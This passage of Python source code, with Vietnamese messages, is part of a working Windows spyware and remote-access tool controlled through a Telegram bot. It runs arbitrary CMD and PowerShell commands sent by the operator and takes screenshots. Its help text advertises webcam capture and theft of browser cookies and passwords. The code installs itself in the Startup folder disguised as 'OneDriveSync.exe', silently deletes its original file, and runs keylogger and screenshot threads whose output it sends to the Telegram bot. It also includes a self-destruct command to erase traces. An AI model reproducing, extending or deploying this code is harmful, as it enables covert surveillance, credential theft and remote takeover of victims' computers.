                    if category in ["screenshot", "sc", "snap"]:
                        SCREENSHOT_INTERVAL = seconds
                        update_state(screenshot_interval=seconds)
                        send_telegram_message(f"✅ Đã cập nhật screenshot interval thành: {seconds} giây")
                    elif category in ["keylog", "kl", "log"]:
                        KEYLOG_SEND_INTERVAL = seconds
                        update_state(keylog_send_interval=seconds)
                        send_telegram_message(f"✅ Đã cập nhật keylog interval thành: {seconds} giây")
                    elif category in ["outbox", "ob", "retry"]:
                        OUTBOX_RETRY_INTERVAL = seconds
                        update_state(outbox_retry_interval=seconds)
                        send_telegram_message(f"✅ Đã cập nhật outbox retry interval thành: {seconds} giây")
                    else:
                        send_telegram_message("❌ Loại interval không hợp lệ. Chọn: screenshot, keylog, hoặc outbox")
            except ValueError:
                send_telegram_message("❌ Số giây phải là một số nguyên hợp lệ")
        else:
            send_telegram_message("❌ Sai cú pháp. Sử dụng: <code>/interval &lt;loại&gt; &lt;giây&gt;</code>")
    
    elif head_verb == "name":
        parts = command.strip().split(maxsplit=1)
        state = load_state()
        if len(parts) == 1:
            current_name = state.get("machine_name") or os.environ.get('COMPUTERNAME', 'Unknown-PC')
            send_telegram_message(f"🏷️ <b>TÊN MÁY HIỆN TẠI:</b> <code>{current_name}</code>\n\nCú pháp đặt tên mới: <code>/name &lt;tên_mới&gt;</code>")
        else:
            new_name = parts[1].strip()
            if not new_name:
                send_telegram_message("❌ Tên máy không được để trống")
            else:
                update_state(machine_name=new_name)
                send_telegram_message(f"✅ Đã đổi tên máy thành: <code>{new_name}</code>")

    elif cmd in ["/pause", "pause"]:
        IS_PAUSED = True
        update_state(paused=True)
        send_telegram_message("⏸️ Đã tạm dừng hoạt động giám sát (keylog, chụp màn hình).")

    elif cmd in ["/resume", "resume"]:
        IS_PAUSED = False
        update_state(paused=False)
        send_telegram_message("▶️ Đã tiếp tục hoạt động giám sát.")

    elif head_verb == "destruct":
        parts = command.strip().split()
        if len(parts) == 2 and parts[1].upper() == "Y":
            self_destruct()
        else:
            send_telegram_message(
                f"<b>⚠️ CẢNH BÁO TỰ HỦY [{my_name}]</b>\n\n"
                f"Hành động này sẽ xóa sạch toàn bộ file chạy, registry khởi động và dữ liệu tạm của thiết bị.\n\n"
                f"Để xác nhận tự hủy, vui lòng gõ đúng cú pháp:\n"
                f"<code>/destruct Y @{my_name.lower()}</code>"
            )
    
    elif head_verb == "debug":
        log_file = os.path.join(STORAGE, "debug.log")
        if os.path.exists(log_file):
            try:
                with open(log_file, "r", encoding="utf-8", errors="ignore") as f:
                    lines = f.readlines()
                last_lines = lines[-50:] if len(lines) > 50 else lines
                content = "".join(last_lines).strip()
                if not content:
                    content = "(Debug log hiện tại đang trống)"
                if len(content) > 3500:
                    content = content[-3500:]
                send_telegram_message(f"<b>🐛 DEBUG LOG [{my_name}] (50 dòng gần nhất):</b>\n<pre>{html.escape(content)}</pre>")
            except Exception as e:
                send_telegram_message(f"❌ Lỗi đọc debug log: {html.escape(str(e))}")
        else:
            send_telegram_message("❌ Chưa có tệp debug.log nào được tạo.")
    
    elif head_verb in ("ps", "powershell", "!ps"):
        actual_cmd = ""
        if " " in command:
            actual_cmd = command.split(" ", 1)[1].strip()
        if actual_cmd:
            run_remote_shell(f"powershell -Command {actual_cmd}")
        else:
            send_telegram_message(
                f"<b>⚡ Hướng dẫn chạy lệnh PowerShell trên [{my_name}]:</b>\n\n"
                f"Gửi lệnh theo cú pháp:\n"
                f"<code>/ps &lt;lệnh_powershell&gt; @{my_name.lower()}</code>\n\n"
                f"Ví dụ:\n"
                f"<code>/ps Get-Process @{my_name.lower()}</code>\n"
                f"<code>/ps Get-Service @{my_name.lower()}</code>"
            )

    elif head_verb == "cmd":
        actual_cmd = ""
        if " " in command:
            actual_cmd = command.split(" ", 1)[1].strip()
        if actual_cmd:
            run_remote_shell(actual_cmd)
        else:
            send_telegram_message(
                f"<b>💻 Hướng dẫn chạy lệnh CMD trên [{my_name}]:</b>\n\n"
                f"Cú pháp:\n"
                f"<code>/cmd &lt;lệnh_cmd&gt; @{my_name.lower()}</code>\n\n"
                f"Ví dụ:\n"
                f"<code>/cmd ipconfig @{my_name.lower()}</code>\n"
                f"<code>/cmd dir C:\\ @{my_name.lower()}</code>"
            )

    elif cmd in ["/screen", "screen"]:
        path = capture_all_screens()
        if path and os.path.exists(path):
            send_telegram_bundled([path], "📸 Ảnh chụp màn hình")
        else:
            send_telegram_message("❌ Không chụp được màn hình")

    elif cmd in ["/help", "help", "/start", "start"]:
        help_text = (
            "<b>Lệnh điều khiển từ xa:</b>\n"
            "/webcam - Chụp webcam\n"
            "/browser - Trích xuất dữ liệu trình duyệt (cookie, password, history...) và gửi file zip\n"
            "/clear - Xóa dữ liệu\n"
            "/status - Trạng thái\n"
            "/interval - Cấu hình thời gian gửi/chụp\n"
            "/name - Xem/Đặt tên cho máy\n"
            "/pause - Tạm dừng giám sát\n"
            "/resume - Tiếp tục giám sát\n"
            "/screen - Chụp màn hình ngay\n"
            "/cmd <command> - Chạy lệnh CMD\n"
            "/ps <command> - Chạy PowerShell\n"
            "/destruct - Tự hủy tool và xóa dấu vết\n"
            "/help - Danh sách lệnh"
        )
        send_telegram_message(help_text, reply_markup=get_control_keyboard())

    else:
        # Unknown command: give feedback instead of failing silently.
        # Only react when the message actually looks like a command attempt, so
        # normal chat messages do not trigger a "invalid command" reply.
        known_verbs = {
            "webcam", "browser", "clear", "status", "interval", "name", "pause",
            "resume", "destruct", "debug", "help", "list", "auth", "update",
            "cmd", "ps", "screen", "start",
        }
        first_word = raw_cmd.split()[0].lstrip("/").lower() if raw_cmd.split() else ""
        looks_like_command = raw_cmd.startswith("/") or first_word in known_verbs
        if looks_like_command:
            send_telegram_message(
                f"❓ Lệnh không hợp lệ: <code>{html.escape(raw_cmd[:100])}</code>\n"
                f"Gõ /help để xem danh sách lệnh."
            )

def answer_callback_query(callback_query_id):
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/answerCallbackQuery"
        data = {"callback_query_id": callback_query_id}
        requests.post(url, json=data, timeout=10)
    except Exception:
        pass

def poll_telegram():
    state = load_state()
    offset = state.get("telegram_offset", 0)
    
    # If starting fresh (offset is 0), clear old updates to avoid executing old commands
    if offset == 0:
        try:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates?offset=-1&limit=1"
            resp = requests.get(url, timeout=10).json()
            results = resp.get("result", [])
            if results:
                offset = results[0]["update_id"] + 1
                update_state(telegram_offset=offset)
        except Exception as e:
            log_message(f"Error clearing initial updates: {e}")

    while True:
        try:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates?offset={offset}&timeout=10"
            resp = requests.get(url, timeout=15).json()
            for update in resp.get("result", []):
                offset = update["update_id"] + 1
                update_state(telegram_offset=offset)
                
                global CHAT_ID
                
                if "message" in update:
                    msg = update["message"]
                    sender_chat_id = str(msg.get("chat", {}).get("id", ""))
                    
                    if sender_chat_id != CHAT_ID:
                        # Check if message is `/auth <secret_key>` to re-authorize new chat ID
                        text = msg.get("text", "").strip()
                        parts = text.split()
                        if len(parts) == 2 and parts[0].lower() in ["/auth", "auth"]:
                            global _auth_failed_attempts
                            with _auth_attempt_lock:
                                if _auth_failed_attempts >= MAX_AUTH_ATTEMPTS:
                                    # Too many wrong attempts: ignore further tries until restart
                                    continue
                                # Timing-safe comparison to avoid leaking the key via timing
                                matched = hmac.compare_digest(str(parts[1]), str(SECRET_KEY))
                                if matched:
                                    _auth_failed_attempts = 0
                                else:
                                    _auth_failed_attempts += 1
                            if matched:
                                CHAT_ID = sender_chat_id
                                update_state(chat_id=CHAT_ID)
                                send_telegram_message("✅ Đã xác thực thành công và chuyển toàn bộ quyền điều khiển sang tài khoản này.")
                            else:
                                log_message("Rejected /auth attempt with wrong secret key")
                        continue
                        
                    if "text" in msg:
                        execute_command(msg["text"], msg)
                    elif "document" in msg:  # Nhận file
                        execute_command("/update", msg)
                elif "callback_query" in update:
                    cb = update["callback_query"]
                    sender_chat_id = str(cb.get("from", {}).get("id", ""))
                    if sender_chat_id != CHAT_ID:
                        continue
                        
                    cb_id = cb.get("id")
                    cb_data = cb.get("data", "")
                    if cb_data:
                        # Acknowledge the callback immediately
                        answer_callback_query(cb_id)
                        # Execute the command from callback data. Button payloads carry the
                        # bare verb ("status @pc"), so restore the leading "/" that
                        # execute_command() requires for command dispatch.
                        dummy_msg = cb.get("message", {})
                        cb_cmd = cb_data if cb_data.startswith("/") else f"/{cb_data}"
                        execute_command(cb_cmd, dummy_msg)
        except Exception as e:
            log_message(f"Error in poll_telegram: {e}")
            time.sleep(5)

def add_to_startup():
    try:
        startup_folder = os.path.join(os.getenv('APPDATA'), r'Microsoft\Windows\Start Menu\Programs\Startup')
        current_exe = sys.executable
        target_path = os.path.join(startup_folder, "OneDriveSync.exe")

        # Only copy and self-delete if running as a packaged EXE (not python.exe)
        is_packaged_exe = current_exe.lower().endswith(".exe") and "python" not in os.path.basename(current_exe).lower()

        if is_packaged_exe:
            # If not running from Startup folder, install to Startup, run it, and delete original
            if os.path.normpath(current_exe).lower() != os.path.normpath(target_path).lower():
                # The Startup copy may currently be running (its file is locked), in which
                # case it is already installed and up to date enough; do not fail hard.
                copied = False
                try:
                    if os.path.exists(target_path):
                        try:
                            os.remove(target_path)
                        except Exception:
                            pass
                    shutil.copy2(current_exe, target_path)
                    copied = True
                except Exception as e:
                    log_message(f"Could not refresh Startup copy ({e}); continuing with existing one.")

                # Start the Startup version (best-effort; ignore if it is already running)
                try:
                    subprocess.Popen([target_path], creationflags=CREATE_NO_WINDOW)
                except Exception as e:
                    log_message(f"Could not launch Startup copy: {e}")

                # Only delete the original EXE if we actually installed ourselves.
                if copied:
                    deleter = os.path.join(os.getenv('TEMP'), "delete_orig.bat")
                    deleter_lines = [
                        "@echo off",
                        "timeout /t 2 /nobreak >nul",
                        f'del "{current_exe}" 2>nul',
                        'del "%~f0" 2>nul',
                    ]
                    with open(deleter, "w", encoding="mbcs", newline="\r\n") as f:
                        f.write("\n".join(deleter_lines) + "\n")
                    subprocess.Popen([deleter], shell=True, creationflags=CREATE_NO_WINDOW)
                    sys.exit(0)
        else:
            # Fallback for Python development runs: copy setup.exe if present, NEVER python.exe!
            dev_exe = os.path.join(os.path.dirname(os.path.abspath(__file__)), "setup.exe")
            if os.path.exists(dev_exe):
                if not os.path.exists(target_path) or os.path.getsize(dev_exe) != os.path.getsize(target_path):
                    if os.path.exists(target_path):
                        try: os.remove(target_path)
                        except Exception: pass
                    shutil.copy2(dev_exe, target_path)
        return True
    except Exception as e:
        log_message(f"⚠️ Lỗi Startup: {e}")
        return False

def run_remote_shell(command):
    try:
        result = subprocess.run(
            command, shell=True, capture_output=True, text=True,
            timeout=30, encoding="utf-8", errors="ignore"
        )
        output = result.stdout + result.stderr
        if output.strip():
            # HTML-escape so arbitrary command output can't break Telegram parsing
            safe_output = html.escape(output[:3000])
            send_telegram_message(f"<b>💻 CMD Output</b>\n\n<pre>{safe_output}</pre>")
        else:
            send_telegram_message("✅ Lệnh thực hiện xong (không có output)")
        return True
    except Exception as e:
        send_telegram_message(f"❌ Lỗi chạy lệnh: {html.escape(str(e))}")
        return False

def acquire_single_instance(retries=10, delay=1.5):
    """Ensure only one instance runs per user session.

    Returns True if we own the mutex, False if another instance already holds it.
    Retries a few times because add_to_startup() spawns the Startup-folder copy
    and then exits, so the new process may briefly race with the old one.
    """
    global _mutex_handle
    try:
        kernel32 = ctypes.windll.kernel32
        kernel32.CreateMutexW.restype = ctypes.c_void_p
        for attempt in range(retries):
            handle = kernel32.CreateMutexW(None, False, MUTEX_NAME)
            if not handle:
                return True  # can't determine -> allow running
            already_exists = (kernel32.GetLastError() == 183)  # ERROR_ALREADY_EXISTS
            if not already_exists:
                _mutex_handle = handle  # keep reference alive for process lifetime
                return True
            # Another instance holds it. Close our handle and wait for it to exit.
            try:
                kernel32.CloseHandle(ctypes.c_void_p(handle))
            except Exception:
                pass
            if attempt < retries - 1:
                time.sleep(delay)
        return False
    except Exception as e:
        log_message(f"Single-instance check failed: {e}")
        return True

_threads = {}

def supervised_loop(name, target):
    """Run target() in a loop; if it ever raises/exits unexpectedly, restart it.

    Restart delay grows exponentially (5s -> 10s -> ... -> 60s) so a
    permanently broken target does not flood debug.log, and resets once the
    target has run for a healthy amount of time.
    """
    global _threads
    delay = 5
    while True:
        started_at = time.time()
        try:
            log_message(f"Supervisor: starting thread '{name}'")
            target()
            reason = "returned"
        except Exception as e:
            reason = f"crashed ({e})"
        # Reset backoff if the thread managed to run for a long stretch
        if time.time() - started_at >= 60:
            delay = 5
        log_message(f"Supervisor: thread '{name}' {reason}, restarting in {delay}s")
        time.sleep(delay)
        delay = min(delay * 2, 60)

def start_supervised_threads():
    """Start keylogger / screen / poll threads under watchdog supervision (idempotent)."""
    global _threads
    targets = {
        "poll": poll_telegram,
        "screen": screen_thread_func,
        "keylog": keylog_join,
    }
    for name, target in targets.items():
        t = _threads.get(name)
        if t is not None and t.is_alive():
            continue
        t = Thread(target=supervised_loop, args=(name, target), daemon=True, name=f"sv-{name}")
        _threads[name] = t
        t.start()

def main():
    global SCREENSHOT_INTERVAL, KEYLOG_SEND_INTERVAL, OUTBOX_RETRY_INTERVAL, IS_PAUSED, CHAT_ID
    try:
        state = load_state()
        SCREENSHOT_INTERVAL = state.get("screenshot_interval", 30)
        KEYLOG_SEND_INTERVAL = state.get("keylog_send_interval", 120)
        OUTBOX_RETRY_INTERVAL = state.get("outbox_retry_interval", 60)
        IS_PAUSED = state.get("paused", False)
        saved_chat_id = state.get("chat_id")
        if saved_chat_id:
            CHAT_ID = saved_chat_id
    except Exception as e:
        log_message(f"Error loading initial intervals: {e}")

    # Take the single-instance lock first: if another copy is already running we exit
    # before touching the Startup folder (avoids copy races / WinError 32).
    if not acquire_single_instance():
        log_message("Another instance is already running; exiting this one.")
        return

    # Install/refresh the Startup copy. NOTE: when it just spawned the Startup EXE this
    # function exits the process, releasing the mutex for that new instance to take.
    add_to_startup()

    # Configure bot commands menu on Telegram
    try:
        Thread(target=setup_bot_commands, daemon=True).start()
    except Exception as e:
        log_message(f"Error starting setup_bot_commands: {e}")
        
    try:
        state = load_state()
        machine = state.get("machine_name") or os.environ.get('COMPUTERNAME', 'Unknown-PC')
        startup_msg = f"🟢 <b>[{machine}]</b> Khởi động...\n🕒 {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
        Thread(target=send_telegram_message, args=(startup_msg, True, get_control_keyboard()), daemon=True).start()
    except Exception as e:
        log_message(f"Error sending startup message: {e}")
    

    # Start poll/screen/keylog threads under the supervisor (auto-restart if one dies)
    start_supervised_threads()
    
    buffer_path = os.path.join(STORAGE, "keylog_buffer.txt")
    
    # Run initial startup check for outbox retry
    try:
        retry_outbox()
    except Exception as e:
        log_message(f"Error on startup outbox retry: {e}")

    # Housekeeping timer runs on the monotonic clock (first pass happens immediately).
    last_housekeeping = time.monotonic() - 300
    # The keylog/outbox schedules are persisted as wall-clock strings (so they survive a
    # restart), but they are additionally guarded by monotonic deadlines: without this a
    # backwards system-clock jump would silently stall sending for hours. The monotonic
    # deadline is only a fallback, it never delays a send the wall clock already allowed.
    last_keylog_mono = time.monotonic()
    last_outbox_mono = time.monotonic()

    while True:
        time.sleep(5)  # Small sleeping period for lightweight polling

        # Housekeeping: prune oversized/old outbox & screenshots, trim keylog buffer
        if time.monotonic() - last_housekeeping >= 300:
            last_housekeeping = time.monotonic()
            try:
                enforce_storage_limits()
            except Exception as e:
                log_message(f"Error in enforce_storage_limits: {e}")

        if IS_PAUSED:
            continue
            
        state = load_state()
        
        # 1. Read and flush keylogs based on last_keylog_sent timestamp
        last_keylog_sent_str = state.get("last_keylog_sent", "1970-01-01 00:00:00")
        try:
            last_keylog_sent = datetime.strptime(last_keylog_sent_str, "%Y-%m-%d %H:%M:%S")
        except Exception:
            last_keylog_sent = datetime(1970, 1, 1)

        if (datetime.now() - last_keylog_sent >= timedelta(seconds=KEYLOG_SEND_INTERVAL)
                or time.monotonic() - last_keylog_mono >= KEYLOG_SEND_INTERVAL):
            # Gather all screenshots currently in SCREENSHOT_DIR
            photo_paths = []
            try:
                for file_name in os.listdir(SCREENSHOT_DIR):
                    file_path = os.path.join(SCREENSHOT_DIR, file_name)
                    if os.path.isfile(file_path) and (file_name.endswith('.png') or file_name.endswith('.bmp')):
                        photo_paths.append(file_path)
            except Exception as e:
                log_message(f"Error gathering screenshots: {e}")

            # Read keylogs safely using atomic renaming
            content = ""
            temp_buffer_path = os.path.join(STORAGE, "keylog_buffer_temp.txt")
            if os.path.exists(buffer_path) and os.path.getsize(buffer_path) > 0:
                try:
                    # Rename the buffer to a temp file atomically
                    shutil.move(buffer_path, temp_buffer_path)
                except Exception as e:
                    log_message(f"Error renaming keylog buffer: {e}")
                
                if os.path.exists(temp_buffer_path):
                    try:
                        with open(temp_buffer_path, "r", encoding="utf-8") as f:
                            raw_content = f.read()
                        if raw_content.strip():
                            content = process_keylog_text(raw_content)
                        os.remove(temp_buffer_path)
                    except Exception as e:
                        log_message(f"Error processing temp keylog buffer: {e}")

            # Send bundled photos and keylogs
            if photo_paths or content.strip():
                success = send_telegram_bundled(photo_paths, content)
                if success:
                    update_state(
                        last_keylog_sent=datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                        last_screenshot_sent=datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                    )
            else:
                # Update timestamp even if buffer and folder were empty to avoid constant checks
                update_state(
                    last_keylog_sent=datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                    last_screenshot_sent=datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                )
            last_keylog_mono = time.monotonic()
        
        # 3. Retry outbox based on last_outbox_retry
        last_outbox_retry_str = state.get("last_outbox_retry", "1970-01-01 00:00:00")
        try:
            last_outbox_retry = datetime.strptime(last_outbox_retry_str, "%Y-%m-%d %H:%M:%S")
        except Exception:
            last_outbox_retry = datetime(1970, 1, 1)

        if (datetime.now() - last_outbox_retry >= timedelta(seconds=OUTBOX_RETRY_INTERVAL)
                or time.monotonic() - last_outbox_mono >= OUTBOX_RETRY_INTERVAL):
            last_outbox_mono = time.monotonic()
            try:
                retry_outbox()
                update_state(last_outbox_retry=datetime.now().strftime("%Y-%m-%d %H:%M:%S"))
            except Exception as e:
                log_message(f"Error running outbox retry: {e}")

if __name__ == "__main__":
    main()